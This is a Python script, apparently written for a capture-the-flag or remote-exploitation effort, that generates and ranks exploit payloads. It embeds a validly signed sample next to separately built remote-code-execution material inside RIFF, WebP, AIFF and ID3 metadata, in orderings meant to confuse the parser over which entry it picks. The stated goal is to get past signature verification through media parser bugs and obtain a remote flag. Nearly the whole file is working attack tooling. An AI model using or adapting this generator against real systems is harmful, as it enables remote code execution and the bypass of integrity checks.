#!/usr/bin/env python3
"""Build a compact queue for RIFF/WebP/AIFF/ID3 media metadata parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-media-metadata-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_code(name: str) -> bytes:
    mapping = {
        "Save": b"SAVE",
        "Digest": b"DGST",
        "Payload": b"PAYL",
        "Sig": b"SIG_",
        "Data": b"DATA",
        "Hash": b"HASH",
        "Inner": b"INNR",
        "Active": b"ACTV",
        "ActiveIndex": b"AIDX",
        "CurrentSave": b"CSAV",
        "CurrentDigest": b"CDGS",
        "NextSave": b"NSAV",
        "NextDigest": b"NDGS",
        "CurrentPayload": b"CPAY",
        "CurrentSig": b"CSIG",
        "NextPayload": b"NPAY",
        "NextSig": b"NSIG",
        "CurrentData": b"CDAT",
        "CurrentHash": b"CHSH",
        "NextData": b"NDAT",
        "NextHash": b"NHSH",
        "CurrentInner": b"CINR",
        "NextInner": b"NINR",
        "Inner0": b"INR0",
        "Inner1": b"INR1",
    }
    if name in mapping:
        return mapping[name]
    return re.sub(r"[^A-Za-z0-9]+", "", name.upper()).encode("ascii")[:4].ljust(4, b"_")


def xml_escape(value: bytes) -> bytes:
    return value.replace(b"&", b"&amp;").replace(b"<", b"&lt;").replace(b">", b"&gt;").replace(b'"', b"&quot;")


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown media metadata value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def riff_chunk(fourcc: bytes, data: bytes) -> bytes:
    padded = data + (b"\x00" if len(data) % 2 else b"")
    return fourcc + struct.pack("<I", len(data)) + padded


def riff_file(form: bytes, chunks: list[bytes]) -> bytes:
    body = form + b"".join(chunks)
    return b"RIFF" + struct.pack("<I", len(body)) + body


def list_info_chunk(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    subchunks = [riff_chunk(field_code(name), field_value(name, value, value_mode) + b"\x00") for name, value in fields]
    return riff_chunk(b"LIST", b"INFO" + b"".join(subchunks))


def wave_fmt_chunk() -> bytes:
    return riff_chunk(b"fmt ", struct.pack("<HHIIHH", 1, 1, 8000, 8000, 1, 8))


def media_riff(form: bytes, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    chunks = []
    if form == b"WAVE":
        chunks.append(wave_fmt_chunk())
    chunks.extend(list_info_chunk(group, value_mode) for group in groups)
    if form == b"WAVE":
        chunks.append(riff_chunk(b"data", b""))
    return riff_file(form, chunks)


def media_webp(kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    chunks = []
    for group in groups:
        text = fields_text(group, value_mode)
        if kind == "webp_xmp":
            data = b"<x:xmpmeta xmlns:x=\"adobe:ns:meta/\" xmlns:c=\"cucumber\">" + xml_escape(text) + b"</x:xmpmeta>"
            chunks.append(riff_chunk(b"XMP ", data))
        elif kind == "webp_exif":
            chunks.append(riff_chunk(b"EXIF", b"Exif\x00\x00" + text))
        else:
            chunks.append(riff_chunk(b"ICCP", text))
    return riff_file(b"WEBP", chunks)


def aiff_chunk(fourcc: bytes, data: bytes) -> bytes:
    padded = data + (b"\x00" if len(data) % 2 else b"")
    return fourcc + struct.pack(">I", len(data)) + padded


def media_aiff(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    chunks = []
    for group in groups:
        chunks.append(aiff_chunk(b"ANNO", fields_text(group, value_mode)))
        for name, value in group:
            chunks.append(aiff_chunk(field_code(name), field_value(name, value, value_mode)))
    body = b"AIFF" + b"".join(chunks)
    return b"FORM" + struct.pack(">I", len(body)) + body


def synchsafe(size: int) -> bytes:
    return bytes([(size >> 21) & 0x7F, (size >> 14) & 0x7F, (size >> 7) & 0x7F, size & 0x7F])


def id3_frame(frame_id: bytes, data: bytes) -> bytes:
    return frame_id + struct.pack(">I", len(data)) + b"\x00\x00" + data


def media_id3(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    frames = []
    for group in groups:
        frames.append(id3_frame(b"COMM", b"\x03eng\x00" + fields_text(group, value_mode)))
        for name, value in group:
            frames.append(id3_frame(b"TXXX", b"\x03" + name.encode("ascii") + b"\x00" + field_value(name, value, value_mode)))
    body = b"".join(frames)
    return b"ID3\x04\x00\x00" + synchsafe(len(body)) + body


def make_media(media_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    if media_kind == "wave_info":
        return media_riff(b"WAVE", groups, value_mode)
    if media_kind == "avi_info":
        return media_riff(b"AVI ", groups, value_mode)
    if media_kind in {"webp_xmp", "webp_exif", "webp_icc"}:
        return media_webp(media_kind, groups, value_mode)
    if media_kind == "aiff_text":
        return media_aiff(groups, value_mode)
    if media_kind == "id3v2":
        return media_id3(groups, value_mode)
    raise ValueError(f"unknown media metadata kind {media_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    media_kind = str(rec.get("media_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if media_kind in {"wave_info", "webp_xmp", "id3v2"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"media_kind:{rec.get('media_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, media_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, media_kind, value_mode, make_media(media_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    media_kinds = ["wave_info", "avi_info", "webp_xmp", "webp_exif", "webp_icc", "aiff_text", "id3v2"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for media_kind in media_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "media_valid_then_rce_groups", fieldset, media_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "media_rce_then_valid_groups", fieldset, media_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "media_duplicate_fields_valid_then_rce", fieldset, media_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "media_active_next_split",
                    fieldset,
                    media_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "media_index_one_split",
                    fieldset,
                    media_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "media_full_inner_valid_then_rce_groups", "inner", media_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "media_full_inner_duplicate_valid_then_rce", "inner", media_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "media_full_inner_active_next", "inner", media_kind, value_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "media_full_inner_index_one", "inner", media_kind, value_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, media_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_media_meta_{pattern_name}_{fieldset}_{media_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_media_metadata",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "media_kind": media_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in RIFF/WebP/AIFF/ID3 metadata to target media parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_media_metadata_rank"] = idx
        rec["inner_media_metadata_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "media_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("media_kinds", str(rec.get("media_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
